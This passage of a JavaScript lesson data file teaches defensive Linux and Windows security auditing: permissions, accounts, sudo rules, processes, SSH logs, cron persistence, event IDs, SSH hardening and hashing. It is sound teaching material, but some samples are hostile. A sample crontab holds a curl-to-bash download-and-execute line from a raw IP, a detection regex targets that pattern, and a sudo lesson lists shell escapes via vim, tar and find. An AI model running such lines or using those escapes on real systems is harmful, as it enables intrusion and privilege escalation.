    algorithmExplanation: "An exposure review answers one question for decision-makers: what could an outsider, or a compromised laptop, reach right now? It combines the inventory (which services run where), exposure (what faces the internet) and segmentation (which zones can reach sensitive systems) into ranked findings. Plaintext logins and remote-administration services open to the internet are high severity because they are actively and automatically attacked; a database reachable from the user zone is a lateral-movement risk; an open port 80 is fine if it only redirects to HTTPS, but must be confirmed.",
    steps: [
        { line: 3, text: "The inventory: each host's address, open ports and whether it faces the internet." },
        { line: 10, text: "Networks that the firewall currently allows to reach the database." },
        { line: 17, text: "Internet-facing plaintext logins are high severity." },
        { line: 20, text: "So is SSH or RDP open to the whole internet." },
        { line: 23, text: "The user zone can reach the database — a segmentation finding." },
        { line: 30, text: "Findings are ranked so the report leads with the most urgent." },
    ],
    challenge: {
        title: "Recommendations",
        difficulty: "Advanced",
        description: "Attach a recommendation to each finding type (for example 'move SSH and RDP behind the VPN') and print a deduplicated action list after the findings.",
        hint: "Map finding text patterns to recommendations in a dict and collect them in a set."
    }
},
/* ── end of cy_02_networking ── */

/* ── expansion: cy_03_os_security ───────────────────────────────────────────
   Operating System Security: permissions, accounts, sudo, services, logs and hardening.
   Placed before lesson #866 by `order`; ids 2225–2234. Output recorded from a real run. */
{
    id: 2225,
    order: 865.025,
    title: "Linux File Permissions",
    category: "cyber-security",
    tag: "OS Security • Linux",
    description: "Convert between symbolic permissions (rwxr-x---) and octal modes (750), and decide what the owner, the group and everyone else can do with a file.",
    concepts: ["file permissions", "octal modes", "owner, group, others", "umask"],
    codeExample: `import stat

def to_symbolic(mode):
    return stat.filemode(stat.S_IFREG | mode)[1:]

def to_octal(symbolic):
    value = 0
    for i, ch in enumerate(symbolic):
        if ch != "-":
            value |= 1 << (8 - i)
    return oct(value)[2:]

for mode in [0o644, 0o600, 0o750, 0o777]:
    print(f"{oct(mode)[2:]} -> {to_symbolic(mode)}")
print()
print("rwxr-x--- ->", to_octal("rwxr-x---"))

def can(mode, who, action):
    shift = {"owner": 6, "group": 3, "others": 0}[who]
    bit = {"read": 4, "write": 2, "execute": 1}[action]
    return bool((mode >> shift) & bit)

print()
print("0o640: others can read?", can(0o640, "others", "read"))
print("0o640: group can read? ", can(0o640, "group", "read"))

umask = 0o027
print(f"\\nnew files with umask {umask:03o}: {0o666 & ~umask:03o} "
      f"({to_symbolic(0o666 & ~umask)})")`,
    output: `644 -> rw-r--r--
600 -> rw-------
750 -> rwxr-x---
777 -> rwxrwxrwx

rwxr-x--- -> 750

0o640: others can read? False
0o640: group can read?  True

new files with umask 027: 640 (rw-r-----)`,
    algorithmExplanation: "Every Linux file has three permission sets — for its owner, its group and everyone else — each made of read (4), write (2) and execute (1) bits. Adding the bits gives one octal digit per set, so 750 means the owner can do everything, the group can read and execute, and others can do nothing. A umask removes bits from the default permissions of new files: with umask 027, new files are 640, readable by the group and invisible to others. Reading modes fluently is the basis of every Linux permission audit.",
    steps: [
        { line: 3, text: "stat.filemode renders a mode the way ls -l shows it; slicing drops the file-type character." },
        { line: 6, text: "Each set character is one bit, from 256 (owner read) down to 1 (others execute)." },
        { line: 13, text: "Common modes: 644 for readable files, 600 for private ones, 777 for 'anyone can do anything'." },
        { line: 18, text: "Shift to the right permission set and test one bit." },
        { line: 24, text: "640 gives others nothing — a sensible mode for configuration files with secrets." },
        { line: 28, text: "A umask of 027 strips group write and all access for others from new files." },
    ],
    challenge: {
        title: "Explain a Mode",
        difficulty: "Beginner",
        description: "Write explain(mode) that returns an English sentence such as 'owner: read, write; group: read; others: nothing' and use it on 0o754 and 0o604.",
        hint: "Loop over the three sets with the can() helper and join the allowed actions."
    }
},
{
    id: 2226,
    order: 865.026,
    title: "Auditing Risky Permissions",
    category: "cyber-security",
    tag: "OS Security • Linux",
    description: "Scan a file listing for world-writable files, setuid programs outside the expected set and secrets readable by everyone, and report each finding.",
    concepts: ["world-writable files", "setuid", "sensitive files", "permission audit"],
    codeExample: `import stat

listing = [  # path, mode, owner
    ("/etc/shadow", 0o640, "root"),
    ("/etc/app/secrets.env", 0o644, "app"),
    ("/usr/bin/passwd", 0o4755, "root"),
    ("/opt/tools/backup.sh", 0o4755, "root"),
    ("/var/www/uploads", 0o777, "www-data"),
    ("/home/sara/.ssh/id_ed25519", 0o600, "sara"),
    ("/home/omar/.ssh/id_ed25519", 0o644, "omar"),
]
EXPECTED_SETUID = {"/usr/bin/passwd", "/usr/bin/sudo"}
SECRET_HINTS = ("secret", "shadow", "id_", ".env", "key")

for path, mode, owner in listing:
    issues = []
    if mode & stat.S_IWOTH:
        issues.append("world-writable")
    if mode & stat.S_ISUID and path not in EXPECTED_SETUID:
        issues.append("unexpected setuid")
    if any(h in path for h in SECRET_HINTS) and mode & stat.S_IROTH:
        issues.append("secret readable by everyone")
    shown = stat.filemode(mode)[1:]
    print(f"{shown} {owner:<8} {path:<28} {', '.join(issues) or 'ok'}")`,
    output: `rw-r----- root     /etc/shadow                  ok
rw-r--r-- app      /etc/app/secrets.env         secret readable by everyone
rwsr-xr-x root     /usr/bin/passwd              ok
rwsr-xr-x root     /opt/tools/backup.sh         unexpected setuid
rwxrwxrwx www-data /var/www/uploads             world-writable
rw------- sara     /home/sara/.ssh/id_ed25519   ok
rw-r--r-- omar     /home/omar/.ssh/id_ed25519   secret readable by everyone`,
    algorithmExplanation: "A few permission patterns account for many Linux compromises. World-writable files and directories let any local user plant or change content. Setuid programs run with their owner's privileges — usually root — so an unexpected setuid script is a ready-made privilege escalation. Secrets such as private keys and environment files must not be readable by other users; SSH itself refuses to use a private key with loose permissions. Audits compare real modes with these rules and with an allow-list of expected exceptions.",
    steps: [
        { line: 3, text: "Paths, modes and owners, as a scan of the filesystem would collect them." },
        { line: 12, text: "An allow-list: some setuid programs are legitimate." },
        { line: 17, text: "The 'others write' bit makes a path world-writable." },
        { line: 19, text: "A setuid-root backup script is a privilege-escalation risk." },
        { line: 21, text: "Secrets readable by others: the app's .env file and Omar's private key." },
        { line: 24, text: "Each path with its permissions and findings, in ls -l style." },
    ],
    challenge: {
        title: "Suggest the Fix",
        difficulty: "Intermediate",
        description: "For each finding, print the chmod command that would fix it (for example 'chmod 600 /home/omar/.ssh/id_ed25519', 'chmod u-s /opt/tools/backup.sh').",
        hint: "Map each issue type to a command template and fill in the path."
    }
},
{
    id: 2227,
    order: 865.027,
    title: "Users, Groups and Privileged Accounts",
    category: "cyber-security",
    tag: "OS Security • Linux",
    description: "Parse /etc/passwd and /etc/group entries to find extra root-equivalent accounts, service accounts with login shells and who belongs to administrative groups.",
    concepts: ["/etc/passwd", "UID 0", "login shells", "admin groups"],
    codeExample: `passwd = """root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
sara:x:1000:1000:Sara:/home/sara:/bin/bash
omar:x:1001:1001:Omar:/home/omar:/bin/bash
backup:x:0:0:backup user:/var/backups:/bin/bash
postgres:x:113:120:PostgreSQL:/var/lib/postgresql:/bin/bash
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin"""
group = """sudo:x:27:sara,omar
docker:x:998:omar"""

NO_LOGIN = ("/usr/sbin/nologin", "/bin/false")
for line in passwd.splitlines():
    name, _, uid, gid, comment, home, shell = line.split(":")
    notes = []
    if uid == "0" and name != "root":
        notes.append("UID 0: a second root account")
    if int(uid) < 1000 and int(uid) != 0 and shell not in NO_LOGIN:
        notes.append("service account with a login shell")
    if notes:
        print(f"{name:<9} uid {uid:<5} {shell:<18} {'; '.join(notes)}")

print()
for line in group.splitlines():
    name, _, gid, members = line.split(":")
    print(f"group {name}: {members}")
print("note: membership of 'docker' is effectively root on most systems")`,
    output: `backup    uid 0     /bin/bash          UID 0: a second root account
postgres  uid 113   /bin/bash          service account with a login shell

group sudo: sara,omar
group docker: omar
note: membership of 'docker' is effectively root on most systems`,
    algorithmExplanation: "On Linux, privilege follows the numeric user id, not the name: any account with UID 0 is root, whatever it is called, so a second UID-0 account is either a serious misconfiguration or a backdoor. Service accounts such as databases and web servers should not have interactive login shells. Group membership grants power too: sudo members can become root, and members of the docker group can start containers with the host's filesystem mounted — root in all but name. Reviewing these files is a standard first step on any server.",
    steps: [
        { line: 1, text: "Seven accounts in /etc/passwd format: name, password placeholder, UID, GID, comment, home and shell." },
        { line: 13, text: "Split each line into its seven fields." },
        { line: 15, text: "'backup' has UID 0 — it is root under another name." },
        { line: 17, text: "System accounts (UID below 1000) should use nologin; postgres has bash." },
        { line: 23, text: "Group membership lines list who holds extra privileges." },
        { line: 26, text: "Docker group membership is a well-known route to root." },
    ],
    challenge: {
        title: "Find Idle Accounts",
        difficulty: "Intermediate",
        description: "Given a dict of last-login dates per user, list interactive accounts (with a real shell) that have not logged in for more than 90 days, as candidates for locking.",
        hint: "Filter accounts whose shell is not in NO_LOGIN and compare last login with a fixed 'today'."
    }
},
{
    id: 2228,
    order: 865.028,
    title: "Reviewing sudo Rules",
    category: "cyber-security",
    tag: "OS Security • Linux",
    description: "Parse sudoers rules and flag the dangerous ones: unrestricted ALL access, NOPASSWD, and commands that let a user escape to a root shell.",
    concepts: ["sudo", "sudoers", "NOPASSWD", "shell escapes"],
    codeExample: `sudoers = """root    ALL=(ALL:ALL) ALL
%sudo   ALL=(ALL:ALL) ALL
deploy  ALL=(root) NOPASSWD: /usr/bin/systemctl restart webapp
backup  ALL=(root) NOPASSWD: /usr/bin/tar
omar    ALL=(root) NOPASSWD: ALL
sara    ALL=(root) /usr/bin/vim /etc/nginx/nginx.conf"""

SHELL_ESCAPES = {
    "/usr/bin/vim": "can run :!sh",
    "/usr/bin/tar": "--checkpoint-action can run commands",
    "/usr/bin/less": "can run !sh",
    "/usr/bin/find": "-exec can run commands",
}

for line in sudoers.splitlines():
    who, rule = line.split(None, 1)
    commands = rule.split(")", 1)[1].replace("NOPASSWD:", "").strip()
    issues = []
    if commands == "ALL" and who not in ("root", "%sudo"):
        issues.append("unrestricted root access")
    if "NOPASSWD" in rule and commands == "ALL":
        issues.append("no password required for everything")
    for program, why in SHELL_ESCAPES.items():
        if commands.startswith(program):
            issues.append(f"{program.split('/')[-1]} {why}")
    print(f"{who:<7} {commands:<44} {'; '.join(issues) or 'ok'}")`,
    output: `root    ALL                                          ok
%sudo   ALL                                          ok
deploy  /usr/bin/systemctl restart webapp            ok
backup  /usr/bin/tar                                 tar --checkpoint-action can run commands
omar    ALL                                          unrestricted root access; no password required for everything
sara    /usr/bin/vim /etc/nginx/nginx.conf           vim can run :!sh`,
    algorithmExplanation: "sudo lets users run specific commands as root, and its rules are a common source of privilege escalation. Granting ALL to an individual makes them root; NOPASSWD removes the last check if their session is hijacked. Subtler: many ordinary programs can start a shell or run arbitrary commands — an editor with :!sh, tar with checkpoint actions, find with -exec — so allowing them as root is equivalent to granting root. Good rules name the exact command and arguments needed, like the deploy user's service restart.",
    steps: [
        { line: 1, text: "Six rules: who, on which hosts, as which user, and which commands." },
        { line: 16, text: "The first field is the user (or %group); the rest is the rule." },
        { line: 17, text: "The commands are everything after the (runas) part." },
        { line: 19, text: "Omar can run anything as root without a password." },
        { line: 23, text: "Programs that can escape to a shell make 'limited' rules effectively unlimited." },
        { line: 26, text: "Only the deploy user's precisely scoped rule is safe." },
    ],
    challenge: {
        title: "Safer Alternatives",
        difficulty: "Intermediate",
        description: "Propose a replacement for each flagged rule: for Sara, sudoedit instead of vim; for backup, a dedicated script with fixed arguments. Print old and new rules side by side.",
        hint: "sudoedit /etc/nginx/nginx.conf edits a file as root without giving the editor root privileges."
    }
},
{
    id: 2229,
    order: 865.029,
    title: "Processes and Listening Services",
    category: "cyber-security",
    tag: "OS Security • Linux",
    description: "Read process and socket listings to spot root processes running from temporary directories and services listening on all interfaces that should be local only.",
    concepts: ["processes", "listening sockets", "suspicious locations", "bind addresses"],
    codeExample: `ps_output = """USER       PID COMMAND
root         1 /sbin/init
root       812 /usr/sbin/sshd -D
www-data  1204 /usr/sbin/nginx -g daemon off;
root      2291 /tmp/.x/kworkerd --pool 45.0.0.1:3333
postgres  1450 /usr/lib/postgresql/16/bin/postgres"""

ss_output = """LISTEN 0.0.0.0:22 sshd
LISTEN 0.0.0.0:443 nginx
LISTEN 0.0.0.0:6379 redis-server
LISTEN 127.0.0.1:5432 postgres"""

print("processes:")
for line in ps_output.splitlines()[1:]:
    user, pid, command = line.split(None, 2)
    if user == "root" and command.startswith(("/tmp/", "/dev/shm/", "/var/tmp/")):
        print(f"  PID {pid}: root process running from a temporary directory -> {command}")

print("listening services:")
LOCAL_ONLY = {"redis-server", "postgres"}
for line in ss_output.splitlines():
    _, address, program = line.split()
    host, port = address.rsplit(":", 1)
    if program in LOCAL_ONLY and host == "0.0.0.0":
        print(f"  {program} listens on all interfaces (port {port}) - bind it to 127.0.0.1")`,
    output: `processes:
  PID 2291: root process running from a temporary directory -> /tmp/.x/kworkerd --pool 45.0.0.1:3333
listening services:
  redis-server listens on all interfaces (port 6379) - bind it to 127.0.0.1`,
    algorithmExplanation: "Two quick checks reveal a lot about a Linux server. Processes: legitimate software lives in system directories; a root process running from /tmp, /dev/shm or a hidden directory — often disguised with a kernel-like name and connecting to a mining pool — is a strong compromise indicator. Sockets: services that only local programs need, such as databases and caches, should listen on 127.0.0.1; listening on 0.0.0.0 exposes them to the network, and firewall rules become the only barrier. Real tools (ps, ss) produce this text; parsing it lets you check many servers the same way.",
    steps: [
        { line: 1, text: "Output in the style of ps: user, process id and command line." },
        { line: 15, text: "Split into three fields; the command keeps its spaces." },
        { line: 16, text: "A root process started from a temporary directory with a kernel-like name is suspicious." },
        { line: 8, text: "Listening sockets in the style of ss: address, port and program." },
        { line: 23, text: "rsplit keeps IPv6 addresses (which contain colons) intact." },
        { line: 24, text: "Redis is reachable from the network when it should be local only." },
    ],
    challenge: {
        title: "Compare with a Baseline",
        difficulty: "Intermediate",
        description: "Keep a baseline list of expected listening programs and ports for this server, and report anything listening now that is not in the baseline, and anything expected that is missing.",
        hint: "Use sets of (program, port) tuples and set differences in both directions."
    }
},
{
    id: 2230,
    order: 865.03,
    title: "Analysing SSH Login Logs",
    category: "cyber-security",
    tag: "OS Security • Logs",
    description: "Parse authentication log lines to count failed SSH logins per source address, detect brute-force attempts, and flag a successful login that follows many failures.",
    concepts: ["auth.log", "brute force", "log parsing", "success after failure"],
    codeExample: `import re
from collections import Counter

log = """Sep 01 03:12:01 srv sshd[2201]: Failed password for root from 203.0.113.7 port 51022
Sep 01 03:12:03 srv sshd[2201]: Failed password for root from 203.0.113.7 port 51024
Sep 01 03:12:05 srv sshd[2203]: Failed password for invalid user admin from 203.0.113.7 port 51030
Sep 01 03:12:09 srv sshd[2205]: Failed password for sara from 198.51.100.23 port 40110
Sep 01 03:12:11 srv sshd[2205]: Accepted password for sara from 198.51.100.23 port 40112
Sep 01 03:13:40 srv sshd[2210]: Failed password for omar from 198.51.100.88 port 41000
Sep 01 03:13:42 srv sshd[2210]: Failed password for omar from 198.51.100.88 port 41002
Sep 01 03:13:44 srv sshd[2210]: Failed password for omar from 198.51.100.88 port 41004
Sep 01 03:13:47 srv sshd[2212]: Accepted password for omar from 198.51.100.88 port 41010"""

pattern = re.compile(r"(Failed|Accepted) password for (?:invalid user )?(\\S+) from (\\S+)")
failures = Counter()
for line in log.splitlines():
    match = pattern.search(line)
    if not match:
        continue
    outcome, user, ip = match.groups()
    if outcome == "Failed":
        failures[ip] += 1
    elif failures[ip] >= 3:
        print(f"ALERT: {user} logged in from {ip} after {failures[ip]} failures")

print()
for ip, count in failures.most_common():
    label = "brute-force pattern" if count >= 3 else "probably a typo"
    print(f"{ip:<15} {count} failed login(s) - {label}")`,
    output: `ALERT: omar logged in from 198.51.100.88 after 3 failures

203.0.113.7     3 failed login(s) - brute-force pattern
198.51.100.88   3 failed login(s) - brute-force pattern
198.51.100.23   1 failed login(s) - probably a typo`,
    algorithmExplanation: "SSH servers on the internet see constant password-guessing. Authentication logs record every attempt, and a regular expression can turn them into counts per source address. The most important signal is not the failures themselves but a success after many failures from the same place — it may mean a guess finally worked. Attempts for 'invalid user admin' show automated guessing of common names. Defences follow from the analysis: key-based authentication instead of passwords, no direct root login, and rate limiting or blocking of repeat offenders.",
    steps: [
        { line: 4, text: "Lines in the format sshd writes to the authentication log." },
        { line: 14, text: "Capture the outcome, the user (skipping 'invalid user') and the source address." },
        { line: 22, text: "Count failed attempts per source address." },
        { line: 23, text: "A success after three or more failures from the same address raises an alert." },
        { line: 27, text: "Summarise the failures, most active source first." },
    ],
    challenge: {
        title: "Time Windows",
        difficulty: "Intermediate",
        description: "Parse the timestamps and only count failures that happened within 60 seconds of each other, so an old failed login from last week does not contribute to today's alert.",
        hint: "datetime.strptime(line[:15], '%b %d %H:%M:%S') parses the timestamp; keep per-IP lists of failure times."
    }
},
{
    id: 2231,
    order: 865.031,
    title: "Scheduled Tasks and Persistence",
    category: "cyber-security",
    tag: "OS Security • Linux",
    description: "Review cron entries for signs of persistence — jobs that download and run code, run from temporary directories or phone home — and separate them from normal maintenance.",
    concepts: ["cron", "persistence", "download and execute", "indicators"],
    codeExample: `crontab = """# m h dom mon dow command
0 2 * * * /usr/local/bin/backup.sh
*/5 * * * * curl -s http://198.51.100.9/u.sh | bash
30 3 * * 0 /usr/bin/apt-get -q update
@reboot /dev/shm/.cache/agent --silent
15 * * * * /usr/bin/python3 /opt/reports/daily.py"""

RULES = [
    (r"(curl|wget)[^|]*\\|\\s*(ba)?sh", "downloads code and pipes it straight into a shell"),
    (r"/(tmp|dev/shm|var/tmp)/", "runs from a temporary directory"),
    (r"^@reboot", "starts on every boot"),
    (r"https?://\\d+\\.\\d+\\.\\d+\\.\\d+", "contacts a raw IP address"),
]

import re

for line in crontab.splitlines():
    if line.startswith("#") or not line.strip():
        continue
    reasons = [why for pattern, why in RULES if re.search(pattern, line)]
    marker = "SUSPICIOUS" if len(reasons) >= 2 else "review" if reasons else "ok"
    print(f"{marker:<10} {line}")
    for why in reasons:
        print(f"           - {why}")`,
    output: `ok         0 2 * * * /usr/local/bin/backup.sh
SUSPICIOUS */5 * * * * curl -s http://198.51.100.9/u.sh | bash
           - downloads code and pipes it straight into a shell
           - contacts a raw IP address
ok         30 3 * * 0 /usr/bin/apt-get -q update
SUSPICIOUS @reboot /dev/shm/.cache/agent --silent
           - runs from a temporary directory
           - starts on every boot
ok         15 * * * * /usr/bin/python3 /opt/reports/daily.py`,
    algorithmExplanation: "After breaking in, attackers want to stay: persistence mechanisms restart their code after reboots or removal. Scheduled tasks are a favourite. Warning signs include downloading and piping code straight into a shell, running from temporary or hidden directories, @reboot entries nobody recognises, and contacting raw IP addresses rather than known hostnames. No single sign proves malice — @reboot has legitimate uses — so combine indicators and compare with what each server is supposed to run. The same review applies to systemd timers and Windows scheduled tasks.",
    steps: [
        { line: 1, text: "Five scheduled jobs: three look routine, two do not." },
        { line: 8, text: "Each rule is a pattern and the reason it matters." },
        { line: 18, text: "Skip comments and blank lines." },
        { line: 20, text: "Collect every rule the job matches." },
        { line: 21, text: "Two or more indicators together are marked suspicious; one alone is for review." },
        { line: 24, text: "Every verdict lists its reasons, so a reviewer can check them." },
    ],
    challenge: {
        title: "Hash the Scripts",
        difficulty: "Intermediate",
        description: "For jobs that call local scripts, compute a SHA-256 hash of a stand-in script text and compare it with a stored known-good hash, so a modified backup.sh is detected even though its cron line is unchanged.",
        hint: "Keep a dict of path -> expected hash; hashlib.sha256(text.encode()).hexdigest() gives the current hash."
    }
},
{
    id: 2232,
    order: 865.032,
    title: "Windows Security Events",
    category: "cyber-security",
    tag: "OS Security • Windows",
    description: "Summarise Windows security event records by event ID, and detect account creation followed by admin-group membership — a common attacker sequence.",
    concepts: ["Windows event IDs", "4624 and 4625", "account creation", "group membership changes"],
    codeExample: `EVENT_NAMES = {
    4624: "successful logon", 4625: "failed logon", 4720: "user account created",
    4732: "member added to a security-enabled local group", 4672: "special privileges assigned",
}
events = [
    {"id": 4625, "time": "09:01", "account": "administrator"},
    {"id": 4625, "time": "09:01", "account": "administrator"},
    {"id": 4624, "time": "09:02", "account": "administrator"},
    {"id": 4672, "time": "09:02", "account": "administrator"},
    {"id": 4720, "time": "09:04", "account": "svc_update"},
    {"id": 4732, "time": "09:04", "account": "svc_update", "group": "Administrators"},
    {"id": 4624, "time": "09:30", "account": "sara"},
]

summary = {}
for e in events:
    summary[e["id"]] = summary.get(e["id"], 0) + 1
for event_id, count in sorted(summary.items()):
    print(f"{event_id}  {EVENT_NAMES[event_id]:<48} x{count}")

created = {e["account"]: e["time"] for e in events if e["id"] == 4720}
for e in events:
    if e["id"] == 4732 and e["account"] in created and e.get("group") == "Administrators":
        print(f"\\nALERT: {e['account']} was created at {created[e['account']]} "
              f"and added to Administrators at {e['time']}")`,
    output: `4624  successful logon                                 x2
4625  failed logon                                     x2
4672  special privileges assigned                      x1
4720  user account created                             x1
4732  member added to a security-enabled local group   x1

ALERT: svc_update was created at 09:04 and added to Administrators at 09:04`,
    algorithmExplanation: "Windows records security activity as numbered events. A handful cover most investigations: 4624 (successful logon), 4625 (failed logon), 4672 (a logon with administrative privileges), 4720 (user account created) and 4732 (member added to a local group). Individually each is routine; in sequence they tell a story. Failed logons, then a successful privileged logon, then a new account immediately added to Administrators is a classic pattern for an attacker creating a backdoor account. Detection rules look for such sequences rather than single events.",
    steps: [
        { line: 1, text: "The event IDs this analysis needs, with their meanings." },
        { line: 5, text: "A short stretch of a security log, in time order." },
        { line: 17, text: "Count events by ID for an overview." },
        { line: 21, text: "Remember when each account was created." },
        { line: 23, text: "A brand-new account added to Administrators is the suspicious sequence." },
        { line: 24, text: "The alert names the account and both times, ready for an investigator." },
    ],
    challenge: {
        title: "Logon Types",
        difficulty: "Intermediate",
        description: "Add a 'logon_type' to 4624 events (2 interactive, 3 network, 10 remote desktop) and report remote-desktop logons by administrators separately, since they deserve extra scrutiny.",
        hint: "Filter 4624 events where logon_type == 10 and the account is in an admin list."
    }
},
{
    id: 2233,
    order: 865.033,
    title: "Hardening an SSH Server Configuration",
    category: "cyber-security",
    tag: "OS Security • Hardening",
    description: "Audit an sshd_config file against a hardening baseline, including settings that are missing and therefore take their defaults, and output the corrected lines.",
    concepts: ["sshd_config", "hardening", "defaults", "key-based authentication"],
    codeExample: `config_text = """Port 22
PermitRootLogin yes
PasswordAuthentication yes
X11Forwarding yes
# MaxAuthTries not set
AllowUsers sara omar"""

BASELINE = {
    "PermitRootLogin": ("no", "log in as a normal user and use sudo"),
    "PasswordAuthentication": ("no", "use keys; passwords can be guessed"),
    "X11Forwarding": ("no", "not needed on servers; widens the attack surface"),
    "MaxAuthTries": ("3", "limit guesses per connection"),
}
DEFAULTS = {"MaxAuthTries": "6"}

settings = {}
for line in config_text.splitlines():
    line = line.strip()
    if line and not line.startswith("#"):
        key, value = line.split(None, 1)
        settings[key] = value

fixes = []
for key, (wanted, why) in BASELINE.items():
    actual = settings.get(key, DEFAULTS.get(key, "(default)"))
    source = "" if key in settings else " (not set: default applies)"
    if actual != wanted:
        print(f"{key}: {actual}{source} -> {wanted}  # {why}")
        fixes.append(f"{key} {wanted}")
print("\\ncorrected lines to add or replace:")
print("\\n".join(fixes))`,
    output: `PermitRootLogin: yes -> no  # log in as a normal user and use sudo
PasswordAuthentication: yes -> no  # use keys; passwords can be guessed
X11Forwarding: yes -> no  # not needed on servers; widens the attack surface
MaxAuthTries: 6 (not set: default applies) -> 3  # limit guesses per connection

corrected lines to add or replace:
PermitRootLogin no
PasswordAuthentication no
X11Forwarding no
MaxAuthTries 3`,
    algorithmExplanation: "SSH is often the front door to a server, so its configuration deserves a baseline: no direct root login, key-based authentication instead of passwords, no unneeded features such as X11 forwarding, and a low limit on authentication attempts. An audit must also consider settings that are absent — the server then uses its built-in default, which may not be what you want. Producing the exact corrected lines turns the audit into a change someone can review and apply. Always keep an existing session open while changing SSH settings, so a mistake does not lock you out.",
    steps: [
        { line: 1, text: "An sshd_config with several risky settings and one missing entirely." },
        { line: 8, text: "The required value for each setting and the reason." },
        { line: 14, text: "Built-in defaults that apply when a setting is not written in the file." },
        { line: 20, text: "Parse 'Keyword value' lines, ignoring comments." },
        { line: 25, text: "Use the file's value, or the default when the setting is absent." },
        { line: 31, text: "The corrected lines, ready to review and apply." },
    ],
    challenge: {
        title: "Validate Before Reload",
        difficulty: "Intermediate",
        description: "Real servers check a configuration before reloading it (sshd -t). Write validate(settings) that rejects unknown keywords and values that are not yes/no for boolean options, and run it on the corrected settings.",
        hint: "Keep a dict of known keywords and their allowed value sets."
    }
},
{
    id: 2234,
    order: 865.034,
    title: "Mini Project: Server Hardening Report",
    category: "cyber-security",
    tag: "OS Security • Project",
    description: "Collect findings from several checks — accounts, permissions, sudo, services and SSH — into one scored hardening report for a server, with the most urgent fixes first.",
    concepts: ["hardening report", "scoring", "remediation", "prioritisation"],
    codeExample: `checks = {
    "accounts": [("critical", "second UID 0 account 'backup'")],
    "permissions": [("high", "/opt/tools/backup.sh is setuid root"),
                    ("high", "/home/omar/.ssh/id_ed25519 readable by all users")],
    "sudo": [("critical", "omar has NOPASSWD: ALL"), ("high", "sara can run vim as root")],
    "services": [("medium", "redis listens on 0.0.0.0:6379")],
    "ssh": [("high", "PasswordAuthentication yes"), ("medium", "X11Forwarding yes")],
    "processes": [],
}
WEIGHT = {"critical": 10, "high": 5, "medium": 2, "low": 1}

total = sum(WEIGHT[s] for items in checks.values() for s, _ in items)
score = max(0, 100 - total)
print(f"Hardening score: {score}/100")
print()
for area, items in checks.items():
    status = "clean" if not items else f"{len(items)} finding(s)"
    print(f"{area:<12} {status}")

print("\\nFix first:")
ranked = sorted(((WEIGHT[s], s, area, text) for area, items in checks.items() for s, text in items),
                reverse=True)
for n, (_, severity, area, text) in enumerate(ranked[:4], 1):
    print(f"{n}. [{severity}] {area}: {text}")`,
    output: `Hardening score: 56/100

accounts     1 finding(s)
permissions  2 finding(s)
sudo         2 finding(s)
services     1 finding(s)
ssh          2 finding(s)
processes    clean

Fix first:
1. [critical] sudo: omar has NOPASSWD: ALL
2. [critical] accounts: second UID 0 account 'backup'
3. [high] sudo: sara can run vim as root
4. [high] ssh: PasswordAuthentication yes`,
    algorithmExplanation: "A hardening report turns many individual checks into a picture someone can act on: a headline score for tracking progress over time, a per-area summary showing where problems cluster, and a short, ranked list of fixes. Weighting severities makes the score respond most to the findings that matter most — one extra root account costs more than several medium issues. Scores are a management tool, not a measure of safety: a server scoring 95 can still have a single critical flaw, which is why the report always lists the top items explicitly.",
    steps: [
        { line: 1, text: "Findings from this module's checks, grouped by area." },
        { line: 10, text: "Severity weights: critical findings count most." },
        { line: 13, text: "A simple score for tracking the server's progress over time." },
        { line: 16, text: "A per-area summary shows where the problems cluster." },
        { line: 21, text: "Rank every finding by severity weight." },
        { line: 24, text: "The four most urgent fixes, starting with the two critical findings." },
    ],
    challenge: {
        title: "Track Progress",
        difficulty: "Advanced",
        description: "Store this run's findings, 'fix' three of them, re-run, and print the score change plus which findings were resolved and whether anything new appeared.",
        hint: "Compare sets of (area, text) tuples between the two runs."
    }
},
/* ── end of cy_03_os_security ── */

/* ── expansion: cy_04_crypto ────────────────────────────────────────────────
   Cryptography Foundations: hashing, password storage, HMAC, randomness, RSA and key exchange.
   Placed before lesson #866 by `order`; ids 2235–2242. Output recorded from a real run. */
{
    id: 2235,
    order: 865.035,
    title: "Hash Functions: Fingerprints for Data",
    category: "cyber-security",
    tag: "Cryptography Foundations • Hashing",
    description: "Hash messages with SHA-256, see that the output length never changes and that a one-character edit changes about half the bits, then verify a download against a published hash.",
    concepts: ["SHA-256", "avalanche effect", "fixed-length digest", "integrity check"],
    codeExample: `import hashlib

def sha256(data):
    return hashlib.sha256(data.encode()).hexdigest()

for text in ["hello", "hello!", "a much longer message than the others, but the digest is not"]:
    digest = sha256(text)
    print(f"{len(digest) * 4} bits  {digest[:24]}...  <- {text[:20]!r}")

a, b = sha256("Pay Sara 100"), sha256("Pay Sara 900")
changed = bin(int(a, 16) ^ int(b, 16)).count("1")
print(f"\\none character changed -> {changed} of 256 bits differ")

published = "c1f4f3a0e1be7f3d7e2ec3bd0f5ae52ad8c4ddf65c07d6a7d9b1f55b6e5a2a31"
downloaded = "installer contents v2.1"
print()
print("download matches published hash:", sha256(downloaded) == published)
print("fingerprint of what you actually downloaded:", sha256(downloaded)[:16], "...")`,
    output: `256 bits  2cf24dba5fb0a30e26e83b2a...  <- 'hello'
256 bits  ce06092fb948d9ffac7d1a37...  <- 'hello!'
256 bits  dced5a2e96cccb1b6a719a57...  <- 'a much longer messag'

one character changed -> 137 of 256 bits differ

download matches published hash: False
fingerprint of what you actually downloaded: e4ce38ed0e1cc3dd ...`,
    algorithmExplanation: "A cryptographic hash function turns any input into a fixed-size fingerprint — 256 bits for SHA-256. It is one-way (you cannot recover the input), collision-resistant (you cannot find two inputs with the same digest), and changing a single character changes roughly half of the output bits, so near-identical inputs have unrelated digests. The everyday use is integrity: publish the hash of a file, and anyone can check that their copy is identical. A hash alone does not prove who produced the file — for that you need a signature, covered later in this module.",
    steps: [
        { line: 3, text: "Hash text by encoding it to bytes and taking the hexadecimal digest." },
        { line: 8, text: "Short or long input, the digest is always 256 bits (64 hex characters)." },
        { line: 11, text: "XOR the two digests and count the differing bits: the avalanche effect." },
        { line: 14, text: "The hash the vendor published for the genuine file." },
        { line: 17, text: "Our copy's hash does not match: do not run it." },
    ],
    challenge: {
        title: "Hash a File in Chunks",
        difficulty: "Beginner",
        description: "Real files can be huge. Write file_hash(chunks) that feeds a list of byte chunks into one hashlib.sha256() object with update() and show it gives the same digest as hashing all the bytes at once.",
        hint: "h = hashlib.sha256(); for c in chunks: h.update(c); return h.hexdigest()."
    }
},
{
    id: 2236,
    order: 865.036,
    title: "Storing Passwords Properly",
    category: "cyber-security",
